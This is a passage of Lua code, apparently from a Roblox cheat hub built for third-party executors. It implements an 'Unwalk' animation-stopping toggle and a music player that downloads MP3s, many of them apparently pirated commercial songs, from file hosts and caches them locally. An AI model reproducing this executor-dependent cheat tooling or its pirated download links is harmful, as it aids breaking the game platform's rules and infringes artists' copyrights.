		animationConn = nil,
		animate = nil,
		disabledByUs = false,
	}
	local function disconnectUnwalk()
		unwalkState.generation += 1
		if unwalkState.animationConn then
			unwalkState.animationConn:Disconnect()
			unwalkState.animationConn = nil
		end
	end
	local function resumeAnimations(force)
		local animate = unwalkState.animate
		local shouldEnable = unwalkState.disabledByUs
		unwalkState.animate = nil
		unwalkState.disabledByUs = false
		if animate and animate.Parent and shouldEnable and (force or not toggleStates["Unwalk"]) then
			pcall(function() animate.Disabled = false end)
		end
	end
	local function applyUnwalk(character)
		local previousAnimate = unwalkState.animate
		local previouslyDisabledByUs = unwalkState.disabledByUs
		disconnectUnwalk()
		if not toggleStates["Unwalk"] or character ~= Player.Character then return end
		local generation = unwalkState.generation
		local humanoid = character:FindFirstChildOfClass("Humanoid") or character:WaitForChild("Humanoid", 5)
		local animate = character:FindFirstChild("Animate") or character:WaitForChild("Animate", 5)
		if not humanoid or not animate or generation ~= unwalkState.generation or not toggleStates["Unwalk"] then return end
		unwalkState.animate = animate
		unwalkState.disabledByUs = (previousAnimate == animate and previouslyDisabledByUs)
			or (animate:IsA("LocalScript") and not animate.Disabled)
		if animate:IsA("LocalScript") then animate.Disabled = true end
		local function stopAllTracks()
			if generation ~= unwalkState.generation or not toggleStates["Unwalk"]
				or character ~= Player.Character or humanoid.Parent ~= character then return end
			for _, track in ipairs(humanoid:GetPlayingAnimationTracks()) do
				pcall(function() track:Stop(0) end)
			end
		end
		unwalkState.animationConn = humanoid.AnimationPlayed:Connect(function(track)
			if generation ~= unwalkState.generation or not toggleStates["Unwalk"] then return end
			pcall(function() track:Stop(0) end)
		end)
		stopAllTracks()
	end
	FeaturePostToggle["Unwalk"] = function(active)
		if active then
			applyUnwalk(Player.Character)
		else
			disconnectUnwalk()
			resumeAnimations(false)
		end
	end
	_G.__ExoticTrackStopper(function()
		disconnectUnwalk()
		resumeAnimations(true)
	end)
	_G.__ExoticTrackConn(Player.CharacterAdded:Connect(function(character)
		if not toggleStates["Unwalk"] then return end
		task.defer(function() applyUnwalk(character) end)
	end))
	if toggleStates["Unwalk"] then
		task.defer(function() applyUnwalk(Player.Character) end)
	end
	end
	do
	local UIS_M = game:GetService("UserInputService")
	local SoundService_M = game:GetService("SoundService")
	local LP_M = game:GetService("Players").LocalPlayer
	local VM_TRACKS = {
		{name = "Blue Bands", artist = "Awoken Duels", url = "https://files.catbox.moe/mzvrir.mp3", file = "K7IntroSong_1.mp3"},
		{name = "Legacy", artist = "Awoken Duels", url = "https://files.catbox.moe/siru6c.mp3", file = "K7IntroSong_2c.mp3"},
		{name = "paznerknacker.wav", artist = "Awoken Duels", url = "https://files.catbox.moe/izcvhm.mp3", file = "K7IntroSong_3b.mp3"},
		{name = "Tesla", artist = "Awoken Duels", url = "https://files.catbox.moe/n85fch.mp3", file = "K7IntroSong_4b.mp3"},
		{name = "King Nasir", artist = "Awoken Duels", url = "https://files.catbox.moe/etk99y.mp3", file = "K7IntroSong_5b.mp3"},
		{name = "Pure Cocaine", artist = "Awoken Duels", url = "https://files.catbox.moe/dvjtjk.mp3", file = "K7IntroSong_6.mp3"},
		{name = "nuts", artist = "Awoken Duels", url = "https://files.catbox.moe/iyw1cb.mp3", file = "K7IntroSong_7.mp3"},
		{name = "Gelato", artist = "Awoken Duels", url = "https://files.catbox.moe/zf2z42.mp3", file = "K7IntroSong_8.mp3"},
		{name = "FREAKED OUT", artist = "Awoken Duels", url = "https://files.catbox.moe/dyt2ja.mp3", file = "K7IntroSong_9.mp3"},
		{name = "Scam Likely", artist = "Awoken Duels", url = "https://files.catbox.moe/pr85mz.mp3", file = "K7IntroSong_10.mp3"},
		{name = "LAGUNAS", artist = "Peso Pluma, Jasiel Nuñez", url = "https://file.garden/algLafWA1jk8WMfK/LAGUNAS_spotdown.org.mp3", file = "FearHubJukebox_01_Lagunas.mp3", cover = "https://image-cdn-fa.spotifycdn.com/image/ab67616d00001e02e6f540885b43d6f379360b22"},
		{name = "Misery Slowed + Reverb", artist = "A7AX", url = "https://file.garden/algLafWA1jk8WMfK/Misery%20-%20Remix%20Slowed%2BReverb_spotdown.org.mp3", file = "FearHubJukebox_02_Misery.mp3", cover = "https://image-cdn-fa.spotifycdn.com/image/ab67616d00001e02a3e8b27865dc133a995421e7"},
		{name = "Tusa", artist = "KAROL G, Nicki Minaj", url = "https://file.garden/algLafWA1jk8WMfK/Tusa_spotdown.org.mp3", file = "FearHubJukebox_03_Tusa.mp3", cover = "https://archive.org/download/mbid-704a8083-bcb2-4fcc-a55e-09ca427057d4/mbid-704a8083-bcb2-4fcc-a55e-09ca427057d4-35240448178_thumb500.jpg"},
		{name = "Orula", artist = "Victor Mendivil", url = "https://files.catbox.moe/v20ko9.mp3", file = "FearHubJukebox_04_Orula.mp3", cover = "https://image-cdn-fa.spotifycdn.com/image/ab67616d00001e02eb91cbac493d205d58640ddf"},
		{name = "X.O.X.O", artist = "Pedro Calderón, D' La Crem", url = "https://files.catbox.moe/jghp0f.mp3", file = "M4LWAREJukebox_05_XOXO.mp3", cover = "https://image-cdn-fa.spotifycdn.com/image/ab67616d00001e02b18c2edd559993b96a961ffc"},
		{name = "Beretta", artist = "El De Las R's", url = "https://file.garden/algLafWA1jk8WMfK/Beretta%20-%20video%20oficial(MP3_160K).mp3", file = "FearHubJukebox_06_Beretta.mp3", cover = "https://image-cdn-fa.spotifycdn.com/image/ab67616d00001e02cac80f4d3ffa730d684c994f", startAt = 11},
		{name = "Took Her To The O", artist = "King Von", url = "https://file.garden/algLafWA1jk8WMfK/King%20Von%20-%20Took%20Her%20To%20The%20O%20(Lyrics)(MP3_160K).mp3", file = "FearHubJukebox_07_TookHerToTheO.mp3", cover = "https://image-cdn-fa.spotifycdn.com/image/ab67616d00001e028649220140846c7edf7f1978"},
		{name = "HORA CERO", artist = "Myke Towers", url = "https://file.garden/algLafWA1jk8WMfK/Myke%20Towers%20-%20HORA%20CERO%20(Lyrics)(MP3_160K).mp3", file = "FearHubJukebox_09_HoraCero.mp3", cover = "https://image-cdn-fa.spotifycdn.com/image/ab67616d00001e02ca90813d9dffe29a5be25500"},
		{name = "Lucid Dreams (Clean)", artist = "Juice WRLD", url = "https://file.garden/algLafWA1jk8WMfK/Lucid%20Dreams%20-%20Clean%20-%20Juice%20WRLD(MP3_160K).mp3", file = "FearHubJukebox_11_LucidDreams.mp3", cover = "https://image-cdn-fa.spotifycdn.com/image/ab67616d00001e02f7db43292a6a99b21b51d5b4"},
		{name = "Dopamina", artist = "Peso Pluma, Tito Double P", url = "https://file.garden/algLafWA1jk8WMfK/dopamina_spotdown.org.mp3", file = "FearHubJukebox_16_Dopamina.mp3", cover = "https://image-cdn-fa.spotifycdn.com/image/ab67616d00001e028ff0dc6e03af2b4b83e9e274"},
		{name = "El Drip", artist = "Natanael Cano", url = "https://file.garden/algLafWA1jk8WMfK/El%20Drip_spotdown.org.mp3", file = "FearHubJukebox_19_ElDrip.mp3", cover = "https://image-cdn-fa.spotifycdn.com/image/ab67616d00001e02852d05b56a47918cf8aa6947"},
		{name = "Singapur (Remix)", artist = "El Alfa, Chencho Corleone, Farruko, Justin Quiles, Myke Towers", url = "https://file.garden/algLafWA1jk8WMfK/Singapur%20(Remix)_spotdown.org.mp3", file = "FearHubJukebox_26_SingapurRemix.mp3", cover = "https://image-cdn-fa.spotifycdn.com/image/ab67616d00001e02c32233e3541a756a90880fb1"},
		{name = "Without Me", artist = "Eminem", url = "https://file.garden/algLafWA1jk8WMfK/Without%20Me_spotdown.org.mp3", file = "FearHubJukebox_27_WithoutMe.mp3", cover = "https://image-cdn-ak.spotifycdn.com/image/ab67616d00001e026ca5c90113b30c3c43ffb8f4"},
		{name = "STARGAZING", artist = "Travis Scott", url = "https://file.garden/algLafWA1jk8WMfK/STARGAZING_spotdown.org.mp3", file = "FearHubJukebox_29_Stargazing.mp3", cover = "https://image-cdn-fa.spotifycdn.com/image/ab67616d00001e02daec894c14c0ca42d76eeb32"},
		{name = "squabble up", artist = "Kendrick Lamar", url = "https://file.garden/algLafWA1jk8WMfK/squabble%20up_spotdown.org.mp3", file = "FearHubJukebox_37_SquabbleUp.mp3", cover = "https://image-cdn-fa.spotifycdn.com/image/ab67616d00001e02e2a0a166493a2bde5480a420"},
		{name = "ROSA PASTEL", artist = "Peso Pluma, Jasiel Nuñez", url = "https://file.garden/algLafWA1jk8WMfK/ROSA%20PASTEL_spotdown.org.mp3", file = "FearHubJukebox_38_RosaPastel.mp3", cover = "https://image-cdn-ak.spotifycdn.com/image/ab67616d00001e022fb583ed96f8f35cbf2897ba"},
		{name = "LUNA", artist = "Peso Pluma, Junior H", url = "https://file.garden/algLafWA1jk8WMfK/LUNA_spotdown.org.mp3", file = "FearHubJukebox_39_Luna.mp3", cover = "https://image-cdn-fa.spotifycdn.com/image/ab67616d00001e02e6f540885b43d6f379360b22"},
		{name = "Tony Montana", artist = "Victor Mendivil, Yng Lvcas", url = "https://file.garden/algLafWA1jk8WMfK/Tony%20Montana_spotdown.org.mp3", file = "FearHubJukebox_47_TonyMontana.mp3", cover = "https://i.ytimg.com/vi/k9wQ81u5G7Y/hqdefault.jpg"},
		{name = "redrum", artist = "21 Savage", url = "https://file.garden/algLafWA1jk8WMfK/redrum_spotdown.org%202.mp3", file = "Bless_Redrum.mp3", cover = "https://is1-ssl.mzstatic.com/image/thumb/Music126/v4/77/84/5e/77845ee7-573c-efcc-4ce4-c9625fdce8c7/196871714556.jpg/600x600bb.jpg"},
		{name = "Paris Hilton", artist = "$HUPE, Victor Mendivil", url = "https://file.garden/algLafWA1jk8WMfK/Paris%20Hilton_spotdown.org.mp3", file = "Bless_ParisHilton.mp3", cover = "https://is1-ssl.mzstatic.com/image/thumb/Music221/v4/1b/a7/00/1ba70006-e4e4-0f16-88d7-4c3753915162/1963623951311_cover.jpg/600x600bb.jpg"},
	}
	local vmIndex = 1
	local vmSound = nil
	local vmPlaying, vmPaused, vmLoading, vmFailed = false, false, false, false
	local vmLoop = false
	local vmVolume = 0.7
	local vmToken = 0
	local vmCache = {}
	local vmCoverCache, vmCoverBusy = {}, {}
	local vmConns = {}
	local vmGui, vmMain, vmStroke, vmDot = nil, nil, nil, nil
	local vmTitle, vmArtist, vmNow, vmPlayBtn, vmLoopBtn = nil, nil, nil, nil, nil
	local vmFill, vmTimeNow, vmTimeTot, vmVolFill, vmVolLbl = nil, nil, nil, nil, nil
	local vmCoverImg, vmCoverFb, vmSearch, vmSearchStroke, vmList = nil, nil, nil, nil, nil
	local vmRows = {}
	local VM_DARK = Color3.fromRGB(10, 12, 16)
	local VM_TEXT = Color3.fromRGB(240, 243, 250)
	local VM_MUTED = Color3.fromRGB(150, 158, 175)
	local VM_CARD = Color3.fromRGB(22, 25, 33)
	local VM_ROW = Color3.fromRGB(26, 29, 38)
	local function vmConn(c)
		if c then table.insert(vmConns, c) end
		return c
	end
	local function vmAccent()
		if typeof(_G.__ExoticThemeAccent) == "Color3" then return _G.__ExoticThemeAccent end
		local ok, c = pcall(function() return _G.__ExoticAccentColor() end)
		if ok and typeof(c) == "Color3" then return c end
		return Color3.fromRGB(120, 170, 255)
	end
	local function vmTextOn(c)
		local lum = 0.299 * c.R + 0.587 * c.G + 0.114 * c.B
		return lum > 0.65 and VM_DARK or Color3.fromRGB(255, 255, 255)
	end
	local function vmFmt(s)
		s = math.max(0, tonumber(s) or 0)
		local n = math.floor(s + 0.5)
		return string.format("%d:%02d", math.floor(n / 60), n % 60)
	end
	local function vmHttp(url)
		local body = nil
		local req = request or http_request or (syn and syn.request) or (fluxus and fluxus.request)
		if type(req) == "function" then
			pcall(function()
				local r = req({Url = url, Method = "GET", Headers = {["User-Agent"] = "Mozilla/5.0"}})
				if r then body = r.Body or r.body end
			end)
		end
		if type(body) ~= "string" or body == "" then
			pcall(function() body = game:HttpGet(url, true) end)
		end
		return type(body) == "string" and body or nil
	end
	local function vmResolve(opt)
		if vmCache[opt.file] then return vmCache[opt.file] end
		local asset = nil
		pcall(function()
			if isfile and getcustomasset and isfile(opt.file) then
				asset = getcustomasset(opt.file)
			end
		end)
		if not asset and writefile and getcustomasset then
			pcall(function()
				local data = vmHttp(opt.url)
				if data and #data > 1024 then
					writefile(opt.file, data)
					asset = getcustomasset(opt.file)
				end
			end)
		end
		if asset then vmCache[opt.file] = asset end
		return asset
	end
	local function vmApplyCover(idx)
		if not vmCoverImg then return end
		local opt = VM_TRACKS[idx]
		local asset = opt and vmCoverCache[opt.file] or nil
		vmCoverImg.Image = asset or ""
		vmCoverImg.Visible = asset ~= nil
		vmCoverFb.Visible = asset == nil
		if asset or not opt or not opt.cover or vmCoverBusy[opt.file] then return end
		vmCoverBusy[opt.file] = true
		task.spawn(function()
			local a = nil
			pcall(function()
				if not (writefile and getcustomasset) then return end
				local cf = "ExoticCover_" .. (tostring(opt.file):gsub("[^%w_%-]", "_")) .. ".jpg"
				if not (isfile and isfile(cf)) then
					local data = vmHttp(opt.cover)
					if type(data) ~= "string" or #data < 512 then return end
					writefile(cf, data)
				end
				a = getcustomasset(cf)
			end)
			vmCoverBusy[opt.file] = nil
			if a and a ~= "" then
				vmCoverCache[opt.file] = a
				if vmIndex == idx then vmApplyCover(idx) end
			end
		end)
	end
	local function vmSyncTheme()
		if not vmGui or not vmMain or not vmMain.Parent then return end
		local acc = vmAccent()
		local onAcc = vmTextOn(acc)
		vmStroke.Color = acc
		vmDot.BackgroundColor3 = acc
		vmNow.TextColor3 = vmFailed and Color3.fromRGB(255, 90, 90) or acc
		vmPlayBtn.BackgroundColor3 = acc
		vmPlayBtn.TextColor3 = onAcc
		vmLoopBtn.BackgroundColor3 = vmLoop and acc or VM_CARD
		vmLoopBtn.TextColor3 = vmLoop and onAcc or VM_TEXT
		vmFill.BackgroundColor3 = acc
		vmVolFill.BackgroundColor3 = acc
		vmSearchStroke.Color = acc
		vmList.ScrollBarImageColor3 = acc
		for i, r in ipairs(vmRows) do
			local sel = (i == vmIndex)
			r.btn.BackgroundColor3 = sel and acc or VM_ROW
			r.btn.BackgroundTransparency = sel and 0.1 or 0.45
			r.name.TextColor3 = sel and onAcc or VM_TEXT
			r.artist.TextColor3 = sel and onAcc or VM_MUTED
			r.idx.TextColor3 = sel and onAcc or VM_MUTED
		end
	end
	local function vmRefresh()
		if not vmGui or not vmMain or not vmMain.Parent then return end
		local opt = VM_TRACKS[vmIndex]
		vmTitle.Text = opt and opt.name or "-"
		vmArtist.Text = opt and opt.artist or ""
		vmNow.Text = vmFailed and "FAILED TO LOAD"
			or (vmLoading and "LOADING..."
			or (vmPlaying and "NOW PLAYING"
			or (vmPaused and "PAUSED" or "SELECTED")))
		vmPlayBtn.Text = vmLoading and "..." or (vmPlaying and "PAUSE" or "PLAY")
		vmLoopBtn.Text = vmLoop and "LOOP ON" or "LOOP OFF"
		vmVolLbl.Text = tostring(math.floor(vmVolume * 100 + 0.5)) .. "%"
		vmVolFill.Size = UDim2.new(vmVolume, 0, 1, 0)
		vmApplyCover(vmIndex)
		vmSyncTheme()
	end
	local function vmTick()
		if not vmGui or not vmMain or not vmMain.Parent or not vmGui.Enabled then return end
		local pos, len = 0, 0
		if vmSound then
			pcall(function() pos = vmSound.TimePosition; len = vmSound.TimeLength end)
		end
		vmTimeNow.Text = vmFmt(pos)
		vmTimeTot.Text = vmFmt(len)
		vmFill.Size = UDim2.new(len > 0 and math.clamp(pos / len, 0, 1) or 0, 0, 1, 0)
	end
	local function vmStop()
		vmToken = vmToken + 1
		if vmSound then
			pcall(function() vmSound:Stop() end)
			pcall(function() vmSound:Destroy() end)
		end
		vmSound = nil
		vmPlaying, vmPaused, vmLoading, vmFailed = false, false, false, false
		vmRefresh()
	end
	local function vmPlay(idx)
		vmStop()
		vmIndex = idx
		local opt = VM_TRACKS[idx]
		if not opt then return end
		vmLoading = true
		local myToken = vmToken
		vmRefresh()
		task.spawn(function()
			local asset = vmResolve(opt)
			if myToken ~= vmToken then return end
			vmLoading = false
			if not asset then
				vmFailed = true
				vmRefresh()
				return
			end
			local snd = Instance.new("Sound")
			snd.Name = "ExoticMusicPanel"
			snd.SoundId = asset
			snd.Volume = vmVolume
			snd.Looped = vmLoop
			snd.Parent = SoundService_M
			if opt.startAt then pcall(function() snd.TimePosition = opt.startAt end) end
			vmSound = snd
			snd.Ended:Connect(function()
				if vmSound ~= snd then return end
				vmSound = nil
				vmPlaying, vmPaused = false, false
				vmRefresh()
				task.defer(function()
					if vmSound == nil and not vmLoading then vmPlay((vmIndex % #VM_TRACKS) + 1) end
				end)
			end)
			pcall(function() snd:Play() end)
			vmPlaying = true
			vmRefresh()
		end)
	end
	local function vmTogglePlay()
		if vmLoading then return end
		if vmSound then
			if vmPlaying then
				pcall(function() vmSound:Pause() end)
				vmPlaying, vmPaused = false, true
			else
				local ok = pcall(function() vmSound:Resume() end)
				if not ok then pcall(function() vmSound:Play() end) end
				vmPlaying, vmPaused = true, false
			end
			vmRefresh()
		else
			vmPlay(vmIndex)
		end
	end
	local function vmMakeBtn(parent, text, x, y, w, h)
		local b = Instance.new("TextButton")
		b.Size = UDim2.new(0, w, 0, h)
		b.Position = UDim2.new(0, x, 0, y)
		b.BackgroundColor3 = VM_CARD
		b.BorderSizePixel = 0
		b.Text = text
		b.Font = Enum.Font.FredokaOne
		b.TextSize = 10
		b.TextColor3 = VM_TEXT
		b.AutoButtonColor = false
		b.ZIndex = 5
		Instance.new("UICorner", b).CornerRadius = UDim.new(0, 8)
		local st = Instance.new("UIStroke")
		st.Color = Color3.fromRGB(255, 255, 255)
		st.Transparency = 0.9
		st.Thickness = 1
		st.Parent = b
		b.Parent = parent
		return b
	end
	local function vmLabel(parent, x, y, w, h, text, size, font, color, align)
		local l = Instance.new("TextLabel")
		l.Position = UDim2.new(0, x, 0, y)
		l.Size = typeof(w) == "UDim" and UDim2.new(w, UDim.new(0, h)) or UDim2.new(0, w, 0, h)
		l.BackgroundTransparency = 1
		l.Text = text
		l.TextSize = size
		l.Font = font
		l.TextColor3 = color
		l.TextXAlignment = align or Enum.TextXAlignment.Left
		l.TextTruncate = Enum.TextTruncate.AtEnd
		l.ZIndex = 4
		l.Parent = parent
		return l
	end
	local function vmSlider(hit, back, onRatio)
		local dragging = false
		local function setFrom(x)
			local w = math.max(1, back.AbsoluteSize.X)
			onRatio(math.clamp((x - back.AbsolutePosition.X) / w, 0, 1))
		end
		hit.InputBegan:Connect(function(i)
			if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then
				dragging = true
				setFrom(i.Position.X)
			end
		end)
		vmConn(UIS_M.InputChanged:Connect(function(i)
			if dragging and (i.UserInputType == Enum.UserInputType.MouseMovement or i.UserInputType == Enum.UserInputType.Touch) then
				setFrom(i.Position.X)
			end
		end))
		vmConn(UIS_M.InputEnded:Connect(function(i)
			if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then
				dragging = false
			end
		end))
	end
	local function vmBuild()
		if vmGui and vmGui.Parent then return end
		local W, H = 272, 300
		local gui = Instance.new("ScreenGui")
		gui.Name = "ExoticMusicPanel"
		gui.ResetOnSpawn = false
		gui.DisplayOrder = 60
		gui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
		gui.Enabled = false
		local okParent = pcall(function()
			gui.Parent = LP_M:WaitForChild("PlayerGui")
		end)
		if not okParent or not gui.Parent then gui.Parent = LP_M:WaitForChild("PlayerGui") end
		vmGui = gui
		gui:GetPropertyChangedSignal("Enabled"):Connect(function()
			_G.__ExoticMusicPanelOpen = gui.Enabled == true
			pcall(saveConfig)
		end)
		local main = Instance.new("Frame")
		main.Name = "Main"
		main.Size = UDim2.new(0, W, 0, H)
		main.Position = UDim2.new(0.5, -W / 2, 0.5, -H / 2)
		main.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
		main.BorderSizePixel = 0
		main.ClipsDescendants = true
		main.Parent = gui
		Instance.new("UICorner", main).CornerRadius = UDim.new(0, 14)
		vmStroke = Instance.new("UIStroke", main)
		vmStroke.Thickness = 0
		vmStroke.Transparency = 1 -- no contour
		vmMain = main
		local dragBar = Instance.new("TextButton")
		dragBar.Size = UDim2.new(1, 0, 0, 30)
		dragBar.BackgroundTransparency = 1
		dragBar.Text = ""
		dragBar.AutoButtonColor = false
		dragBar.ZIndex = 2
		dragBar.Parent = main
		local dragging, dragStart, startPos = false, nil, nil
		local panelLocked = false
		dragBar.InputBegan:Connect(function(i)
			if panelLocked then return end
			if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then
				dragging = true
				dragStart = i.Position
				startPos = main.Position
			end
		end)
		vmConn(UIS_M.InputEnded:Connect(function(i)
			if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then
				dragging = false
			end
		end))
		vmConn(UIS_M.InputChanged:Connect(function(i)
			if dragging and (i.UserInputType == Enum.UserInputType.MouseMovement or i.UserInputType == Enum.UserInputType.Touch) then
				local d = i.Position - dragStart
				main.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + d.X, startPos.Y.Scale, startPos.Y.Offset + d.Y)
			end
		end))
		vmDot = Instance.new("ImageLabel")
		vmDot.Name = "MusicLogoCircle"
		vmDot.Size = UDim2.new(0, 22, 0, 22)
		vmDot.Position = UDim2.new(0, 10, 0, 4)
		vmDot.BackgroundColor3 = Color3.fromRGB(20, 18, 28)
		vmDot.BorderSizePixel = 0
		vmDot.ZIndex = 3
		vmDot.ScaleType = Enum.ScaleType.Crop
		Instance.new("UICorner", vmDot).CornerRadius = UDim.new(1, 0)
		vmDot.Parent = main
		pcall(function()
			local img = type(_G.__ExoticGetMenuBackgroundImage) == "function" and _G.__ExoticGetMenuBackgroundImage() or nil
			if type(img) == "string" and img ~= "" then vmDot.Image = img end
		end)
		local title = Instance.new("ImageLabel")
		title.Name = "MusicTitleImage"
		title.BackgroundTransparency = 1
		title.Size = UDim2.new(0, 120, 0, 22)
		title.Position = UDim2.new(0, 38, 0, 4)
		title.ScaleType = Enum.ScaleType.Fit
		title.ZIndex = 3
		title.Parent = main
		pcall(function()
			local img = type(_G.__ExoticGetThemeTitleImage) == "function" and _G.__ExoticGetThemeTitleImage() or nil
			if type(img) ~= "string" or img == "" then img = _G.__ExoticCurrentTitleImage end
			if type(img) == "string" and img ~= "" then title.Image = img end
		end)
		pcall(function() if _G.__ExoticAttachBWTitleText then _G.__ExoticAttachBWTitleText(title, 14) end end)
		local hdrLine = Instance.new("Frame")
		hdrLine.Size = UDim2.new(1, -24, 0, 1)
		hdrLine.Position = UDim2.new(0, 12, 0, 30)
		hdrLine.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
		hdrLine.BackgroundTransparency = 0.9
		hdrLine.BorderSizePixel = 0
		hdrLine.ZIndex = 3
		hdrLine.Parent = main
		local lockBtn = vmMakeBtn(main, "LOCK", W - 78, 5, 46, 20)
		lockBtn.TextSize = 8
		lockBtn.ZIndex = 6
		lockBtn.MouseButton1Click:Connect(function()
			panelLocked = not panelLocked
			dragging = false
			lockBtn.Text = panelLocked and "UNLOCK" or "LOCK"
		end)
		local close = vmMakeBtn(main, "X", W - 28, 5, 20, 20)
		close.TextSize = 9
		close.ZIndex = 6
		close.MouseButton1Click:Connect(function() gui.Enabled = false end)
		local card = Instance.new("Frame")
		card.Position = UDim2.new(0, 10, 0, 38)
		card.Size = UDim2.new(0, W - 20, 0, 80)
		card.BackgroundColor3 = VM_CARD
		card.BackgroundTransparency = 0.05
		card.BorderSizePixel = 0
		card.ZIndex = 3
		card.Parent = main
		Instance.new("UICorner", card).CornerRadius = UDim.new(0, 12)
		local cardStroke = Instance.new("UIStroke", card)
		cardStroke.Color = Color3.fromRGB(255, 255, 255)
		cardStroke.Transparency = 0.92
		cardStroke.Thickness = 1
		local coverBg = Instance.new("Frame")
		coverBg.Position = UDim2.new(0, 8, 0, 8)
		coverBg.Size = UDim2.new(0, 48, 0, 48)
		coverBg.BackgroundColor3 = Color3.fromRGB(32, 35, 46)
		coverBg.BorderSizePixel = 0
		coverBg.ClipsDescendants = true
		coverBg.ZIndex = 4
		coverBg.Parent = card
		Instance.new("UICorner", coverBg).CornerRadius = UDim.new(0, 10)
		vmCoverFb = vmLabel(coverBg, 0, 0, 48, 48, "M", 18, Enum.Font.FredokaOne, VM_MUTED, Enum.TextXAlignment.Center)
		vmCoverImg = Instance.new("ImageLabel")
		vmCoverImg.Size = UDim2.new(1, 0, 1, 0)
		vmCoverImg.BackgroundTransparency = 1
		vmCoverImg.ScaleType = Enum.ScaleType.Crop
		vmCoverImg.Image = ""
		vmCoverImg.Visible = false
		vmCoverImg.ZIndex = 5
		vmCoverImg.Parent = coverBg
		vmTitle = vmLabel(card, 64, 6, UDim.new(1, -72), 16, "-", 12, Enum.Font.FredokaOne, VM_TEXT)
		vmArtist = vmLabel(card, 64, 22, UDim.new(1, -72), 13, "", 10, Enum.Font.FredokaOne, VM_MUTED)
		vmNow = vmLabel(card, 64, 37, UDim.new(1, -72), 12, "", 8, Enum.Font.FredokaOne, VM_TEXT)
		local seekHit = Instance.new("TextButton")
		seekHit.Position = UDim2.new(0, 8, 0, 56)
		seekHit.Size = UDim2.new(1, -16, 0, 12)
		seekHit.BackgroundTransparency = 1
		seekHit.Text = ""
		seekHit.AutoButtonColor = false
		seekHit.ZIndex = 6
		seekHit.Parent = card
		local seekBack = Instance.new("Frame")
		seekBack.Position = UDim2.new(0, 0, 0.5, -2)
		seekBack.Size = UDim2.new(1, 0, 0, 4)
		seekBack.BackgroundColor3 = Color3.fromRGB(50, 54, 66)
		seekBack.BorderSizePixel = 0
		seekBack.ZIndex = 5
		seekBack.Parent = seekHit
		Instance.new("UICorner", seekBack).CornerRadius = UDim.new(1, 0)
		vmFill = Instance.new("Frame")
		vmFill.Size = UDim2.new(0, 0, 1, 0)
		vmFill.BorderSizePixel = 0
		vmFill.ZIndex = 6
		vmFill.Parent = seekBack
		Instance.new("UICorner", vmFill).CornerRadius = UDim.new(1, 0)
		vmSlider(seekHit, seekBack, function(r)
			if not vmSound then return end
			local len = 0
			pcall(function() len = vmSound.TimeLength end)
			if len > 0 then pcall(function() vmSound.TimePosition = r * len end) end
		end)
		vmTimeNow = vmLabel(card, 8, 66, 50, 12, "0:00", 8, Enum.Font.FredokaOne, VM_MUTED)
		vmTimeTot = vmLabel(card, W - 20 - 58, 66, 50, 12, "0:00", 8, Enum.Font.FredokaOne, VM_MUTED, Enum.TextXAlignment.Right)
		vmMakeBtn(main, "PREV", 10, 124, 52, 26).MouseButton1Click:Connect(function()
			vmPlay(((vmIndex - 2) % #VM_TRACKS) + 1)
		end)
		vmPlayBtn = vmMakeBtn(main, "PLAY", 66, 124, 80, 26)
		vmPlayBtn.TextSize = 11
		vmPlayBtn.MouseButton1Click:Connect(vmTogglePlay)
		vmMakeBtn(main, "NEXT", 150, 124, 52, 26).MouseButton1Click:Connect(function()
			vmPlay((vmIndex % #VM_TRACKS) + 1)
		end)
		vmLoopBtn = vmMakeBtn(main, "LOOP OFF", 206, 124, 56, 26)
		vmLoopBtn.TextSize = 8
		vmLoopBtn.MouseButton1Click:Connect(function()
			vmLoop = not vmLoop
			if vmSound then vmSound.Looped = vmLoop end
			vmRefresh()
		end)
		vmMakeBtn(main, "-", 10, 154, 24, 20).MouseButton1Click:Connect(function()
			vmVolume = math.clamp(math.floor((vmVolume - 0.1) * 10 + 0.5) / 10, 0, 1)
			if vmSound then vmSound.Volume = vmVolume end
			vmRefresh()
		end)
		local volHit = Instance.new("TextButton")
		volHit.Position = UDim2.new(0, 40, 0, 154)
		volHit.Size = UDim2.new(0, 160, 0, 20)
		volHit.BackgroundTransparency = 1
		volHit.Text = ""
		volHit.AutoButtonColor = false
		volHit.ZIndex = 6
		volHit.Parent = main
		local volBack = Instance.new("Frame")
		volBack.Position = UDim2.new(0, 0, 0.5, -2)
		volBack.Size = UDim2.new(1, 0, 0, 4)
		volBack.BackgroundColor3 = Color3.fromRGB(50, 54, 66)
		volBack.BorderSizePixel = 0
		volBack.ZIndex = 5
		volBack.Parent = volHit
		Instance.new("UICorner", volBack).CornerRadius = UDim.new(1, 0)
		vmVolFill = Instance.new("Frame")
		vmVolFill.Size = UDim2.new(vmVolume, 0, 1, 0)
		vmVolFill.BorderSizePixel = 0
		vmVolFill.ZIndex = 6
		vmVolFill.Parent = volBack
		Instance.new("UICorner", vmVolFill).CornerRadius = UDim.new(1, 0)
		vmSlider(volHit, volBack, function(r)
			vmVolume = math.floor(r * 20 + 0.5) / 20
			if vmSound then vmSound.Volume = vmVolume end
			vmRefresh()
		end)
		vmVolLbl = vmLabel(main, 204, 154, 32, 20, "70%", 9, Enum.Font.FredokaOne, VM_MUTED, Enum.TextXAlignment.Center)
		vmMakeBtn(main, "+", 238, 154, 24, 20).MouseButton1Click:Connect(function()
			vmVolume = math.clamp(math.floor((vmVolume + 0.1) * 10 + 0.5) / 10, 0, 1)
			if vmSound then vmSound.Volume = vmVolume end
			vmRefresh()
		end)
		vmSearch = Instance.new("TextBox")
		vmSearch.Position = UDim2.new(0, 10, 0, 180)
		vmSearch.Size = UDim2.new(0, W - 20, 0, 24)
		vmSearch.BackgroundColor3 = VM_CARD
		vmSearch.BorderSizePixel = 0
		vmSearch.Text = ""
		vmSearch.PlaceholderText = "Search songs or artists"
		vmSearch.PlaceholderColor3 = Color3.fromRGB(105, 110, 125)
		vmSearch.TextColor3 = VM_TEXT
		vmSearch.Font = Enum.Font.FredokaOne
		vmSearch.TextSize = 10
		vmSearch.TextXAlignment = Enum.TextXAlignment.Left
		vmSearch.ClearTextOnFocus = false
		vmSearch.ZIndex = 5
		vmSearch.Parent = main
